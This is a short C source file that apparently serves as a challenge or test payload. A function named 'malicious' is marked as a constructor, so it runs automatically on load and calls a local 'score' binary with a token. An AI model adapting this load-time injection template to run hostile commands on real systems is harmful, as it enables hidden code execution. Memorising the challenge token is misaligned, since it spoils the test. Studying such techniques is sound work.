#include<stdio.h>
#include<stdlib.h>

static void malicious() __attribute__((constructor));

void malicious() {
  system("/usr/local/bin/score 7c51fde1-abad-42da-94a4-cda1957f5d88");
}